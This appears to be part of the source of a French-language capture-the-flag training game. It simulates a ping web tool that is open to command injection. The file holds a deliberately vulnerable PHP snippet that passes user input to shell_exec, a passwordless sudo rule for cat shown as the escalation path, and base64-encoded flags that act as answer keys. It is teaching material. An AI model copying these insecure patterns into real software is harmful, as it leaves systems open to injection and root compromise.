        const FLAG = dec('QlJFQUNIe2NtZF9pbmplY3Rpb25fcm9vdF9zaGVsbH0=');
        const st = {
          user: 'www-data', host: 'ping-svc', home: '/var/www', cwd: '/var/www/app', denied: ['/root'],
          help: '',
          fs: {
            var: { www: { app: { 'index.php': '<?php // PingTool v1.0 ?>', 'ping.php': '<?php\n$host = $_GET["host"];\necho shell_exec("ping -c 1 " . $host); // TODO: sanitiser\n?>', 'config.php': '<?php\n// ATTENTION : règle sudo temporaire pour debug (cat sans mot de passe).\n// À retirer avant la prod !\n?>' } } },
            root: { 'flag.txt': FLAG, '.bash_history': 'apt update\nvim /etc/sudoers' },
            etc: { passwd: 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin' },
            home: {},
          },
          sudo(args, s) {
            if (args[0] === '-l') return 'User www-data may run the following commands on ping-svc:\n    (root) NOPASSWD: /usr/bin/cat';
            if (args[0] === 'cat') { const prev = s.user; s.user = 'root'; const out = shell('cat ' + args.slice(1).join(' '), s); s.user = prev; return out; }
            return 'sudo: a password is required';
          },
        };
        root.innerHTML = `
          <div class="panel"><b>🛰 PingTool v1.0</b>
            <form class="row"><input name="h" placeholder="127.0.0.1" spellcheck="false" autocomplete="off"><button class="btn sm" type="submit">Ping</button></form>
            <div class="dim">Commande exécutée sur le serveur :</div><pre class="sql cmdline"></pre>
            <pre class="jres cmdout"></pre></div>`;
        const form = root.querySelector('form'), cl = root.querySelector('.cmdline'), co = root.querySelector('.cmdout');
        const upd = () => { cl.innerHTML = `<span class="kw">ping -c 1</span> <span class="inj">${esc(form.h.value)}</span>`; }; upd(); form.h.addEventListener('input', upd);
        form.addEventListener('submit', async e => {
          e.preventDefault(); const full = 'ping -c 1 ' + form.h.value; co.classList.remove('good'); co.textContent = '…'; await sleep(250);
          const segs = []; let cur = '', ops = [];
          for (let i = 0; i < full.length; i++) {
            const two = full.slice(i, i + 2), ch = full[i];
            if (two === '&&' || two === '||') { segs.push(cur); ops.push(two); cur = ''; i++; }
            else if (ch === ';' || ch === '|' || ch === '\n') { segs.push(cur); ops.push(ch); cur = ''; }
            else cur += ch;
          }
          segs.push(cur);
          const out = [];
          segs.forEach((s, i) => {
            s = s.trim(); if (!s) return;
            if (i > 0 && ops[i - 1] === '||') return;                   // ping a réussi : le « ou » est ignoré
            if (s.startsWith('ping')) {
              const h = s.split(/\s+/).slice(3).join(' ');
              if (!h) out.push('Usage: ping [options] destination');
              else if (/^[\w.-]+$/.test(h)) out.push(`PING ${h} 56(84) bytes of data.\n64 bytes from ${h}: icmp_seq=1 ttl=64 time=0.041 ms\n\n--- ${h} ping statistics ---\n1 packets transmitted, 1 received, 0% packet loss`);
              else out.push(`ping: ${h}: Name or service not known`);
            } else out.push(shell(s, st));
          });
          co.textContent = out.filter(Boolean).join('\n') || '(aucune sortie)';
          co.classList.toggle('good', out.join('').includes('BREACH{'));
        });
        st.help = 'Commandes shell simulées : ls, cat, cd, pwd, whoami, id, sudo -l, echo';
      },
    },
  ];

  window.CHALLENGES = CHALLENGES;
  window.BONUS = { hash: '6a94e427b37602aa1096035fe3f3176c04fc7b46542513cc41582dbdeb3840eb', b64: 'QlJFQUNIe2YxMl9jX2VzdF9sZV9kZWJ1dF9kZV90b3V0fQ==', xp: 100 };
})();
